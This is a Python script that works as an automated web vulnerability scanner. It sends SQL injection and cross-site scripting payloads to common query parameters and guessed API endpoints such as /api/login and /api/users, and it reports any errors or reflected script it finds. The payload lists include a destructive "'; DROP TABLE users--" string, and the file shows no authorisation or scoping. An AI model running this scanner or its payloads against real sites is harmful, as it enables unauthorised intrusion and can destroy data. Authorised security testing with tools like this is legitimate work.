import requests

SQLI_PAYLOADS = [
    "' OR '1'='1",
    "' OR 1=1--",
    "' UNION SELECT null--",
    "1' AND '1'='1",
    "'; DROP TABLE users--"
]

XSS_PAYLOADS = [
    "<script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
    "<svg onload=alert(1)>",
    "'><script>alert(1)</script>",
    "<ScRiPt>alert(1)</ScRiPt>"
]

SQLI_SIGNALS = [
    "sql", "sqlite", "mysql", "syntax error",
    "database", "sequelize", "ora-", "error"
]

def test_get_params(base_url: str, session: requests.Session) -> list:
    findings = []
    common_params = ["q", "search", "id", "query", "name", "user", "email", "page"]

    for param in common_params:
        for payload in SQLI_PAYLOADS + XSS_PAYLOADS:
            vuln_type = "sqli" if payload in SQLI_PAYLOADS else "xss"
            try:
                resp = session.get(
                    base_url + "?" + param + "=" + requests.utils.quote(payload),
                    timeout=5
                )
                body = resp.text.lower()

                if vuln_type == "sqli" and any(s in body for s in SQLI_SIGNALS):
                    findings.append({
                        "vuln_type":  "sqli",
                        "url":        base_url,
                        "input":      param,
                        "payload":    payload,
                        "confidence": "high",
                        "evidence":   "SQL error in response — confirms injection",
                        "response":   resp.text[:150]
                    })
                    break
                elif vuln_type == "xss" and payload in resp.text:
                    findings.append({
                        "vuln_type":  "xss",
                        "url":        base_url,
                        "input":      param,
                        "payload":    payload,
                        "confidence": "high",
                        "evidence":   "XSS payload reflected in response",
                        "response":   resp.text[:150]
                    })
                    break
            except Exception:
                continue

    return findings

def fuzz_api(base_url: str, session: requests.Session) -> list:
    findings = []

    common_endpoints = [
        "/api/search",
        "/api/users",
        "/api/products",
        "/api/login",
        "/api/register",
        "/search",
        "/users",
        "/login",
    ]

    for endpoint in common_endpoints:
        url = base_url.rstrip("/") + endpoint
        try:
            resp = session.get(url, timeout=5)
            if resp.status_code not in (404, 403):
                results = test_get_params(url, session)
                findings.extend(results)
        except Exception:
            continue

    return findings
